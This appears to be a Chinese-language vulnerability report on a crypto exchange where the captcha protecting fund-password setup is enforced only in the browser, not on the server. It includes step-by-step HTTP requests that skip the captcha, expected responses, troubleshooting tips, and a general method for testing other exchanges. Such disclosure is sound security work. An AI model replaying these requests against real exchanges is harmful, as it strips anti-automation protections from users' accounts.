# 交易所「设置资金密码」前端强制 GeeTest、服务端零校验（可全自动完成）

## 0. 一句话结论
前端「資金密碼」弹窗点「獲取驗證碼」时强制加载 GeeTest v4（gcaptcha4.geetest.com，captcha_id
c5e3055be903f26014b9299ecc885efa），chunk `fundpw_page.js` 的发码 payload 里也带 `captcha_response`；
但服务端两个环节都不校验该票据：

- 发码 `POST /user/center/send_email_verify_code`（type=15）不带 `captcha_response` 照样下发真实 6 位邮件码；
- 设置 `POST /user/security/trade_pwd/set` 不带任何 captcha 字段照样写成功。

即「人机校验」只存在于前端，可被脚本全自动完成。

## 1. 前置条件
1. 一个自建普通用户的有效登录会话（只对自己的账号做，避免影响真实用户）：
   - `x-token: <c_token>`
   - `x-au-token: <au_token>`
   - `x-requested-with: XMLHttpRequest`
   - `x-platform: PC`
   - 部分接口还需 query 再带一份 `c_token=<c_token>`；缺任一 → 401。
2. 能读取该账号绑定邮箱收到的邮件（资金密码的验证码走**邮件**，不是短信）。
3. 资金密码字段格式 = `md5(明文)` 的 32 位**小写** hex（取自前端 chunk 原文 + js-md5，非猜测）。

## 2. 复现三步

### Step1 发码（故意不带 captcha_response）
```http
POST https://<HOST>/user/center/send_email_verify_code HTTP/1.1
Content-Type: application/x-www-form-urlencoded
x-token: <c_token>
x-au-token: <au_token>
x-requested-with: XMLHttpRequest
x-platform: PC

type=15&receiver_type=2&email=<绑定邮箱>
```
预期：
```json
HTTP 200 {"code":"0","msg":"suc","data":{"orderId":"8690510731232673792","index":"249"}}
```
同时绑定邮箱真实收到标题「設置資金密碼」的邮件，含 6 位数字码。
（`orderId` 为 19 位雪花号；`type=15` 是"设置资金密码"场景，不同场景 type 不同，值必须从前端 chunk 取）

### Step2 设置资金密码（不带任何 captcha 票据）
```http
POST https://<HOST>/user/security/trade_pwd/set HTTP/1.1
Content-Type: application/x-www-form-urlencoded
x-token: <c_token>
x-au-token: <au_token>
x-requested-with: XMLHttpRequest
x-platform: PC

trade_pwd=<md5(新密码)>&trade_pwd2=<md5(新密码)>&order_id=<Step1 的 orderId>&verify_code=<6位邮件码>&type=1
```
预期：
```json
HTTP 200 {"code":"0","msg":"suc","data":true,"succ":true}
```

### Step3 回读生效（必做，排除"假成功"）
```http
GET https://<HOST>/user/center/get_base_info?c_token=<c_token>
x-token: <c_token>
x-au-token: <au_token>
x-requested-with: XMLHttpRequest
x-platform: PC
```
预期（动作前先取一份基线）：
```json
HTTP 200 {"code":"0","data":{"userId":"<uid>","bindTradePwd":true,"bindGA":false,"verifyStatus":0,"kycLevel":0, ...}}
```
判据：`bindTradePwd` 由 `false` → `true`。只有这一步变了，才算真生效。

## 3. 字段/接口的取得方式（不要猜）
- 前端 chunk（本例 `fundpw_page.js` 与 chunk `1378-*.js` 模块 78558）导出 `Mb = /user/security/trade_pwd/set`；
  发码 payload 里带 `captcha_response`，证明前端设计上是要票据的。
- 一次真实浏览器操作即可确认 captcha_id：打开弹窗点「獲取驗證碼」→ Network 出现
  `gcaptcha4.geetest.com` 加载，init 参数含 `captcha_id`。

## 4. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 401 / `code` 非 "0" | 缺 `x-au-token` 或 query 里的 `c_token`；会话已过期 |
| 发码 200 但邮箱没信 | 邮箱写错 / 进垃圾箱 / 同一 type 频率限制（等 60s 再发） |
| `verify_code` 报错 | 邮件码分钟级时效、一次性；`order_id` 必须是紧邻上一次发码返回的那个，过期重发 |
| 设置返回非 0 | `trade_pwd` 不是 32 位小写 md5；两次不一致 |
| 落到别的场景 | `type` 值不对（改登录密码/提币码各有自己的 type），必须从前端 chunk 确认 |

## 5. 影响与边界
- 这是"安全控制只做在客户端"的典型：登录态下，设置资金密码的防钓鱼/防批量改密门槛消失，
  攻击者可全自动完成（脚本化体验 cp 的钓鱼链会更容易）。
- 单独定级 low：仍需一个有效登录会话 + 对该账号绑定邮箱的读取权，本身不构成越权。
- 与同站提幣码链路（type=14 同样免 GeeTest）叠加后，结论升级为：**登录后资金操作的二次人机校验整体未在服务端落地**。
- 本条目未涉及他人数据与资金，也不改变余额；属于"控制缺失"实证，不是资金盗取链。
- 同类目标判据：任何"前端挂 GeeTest/reCAPTCHA、业务走 JSON/form API"的交易所账户安全面，
  都可用 Step1→Step3 三段法（发码不带票据 → 提交不带票据 → 回读状态位）验证；阴性时先排除边缘层（Cloudflare/代理页）。
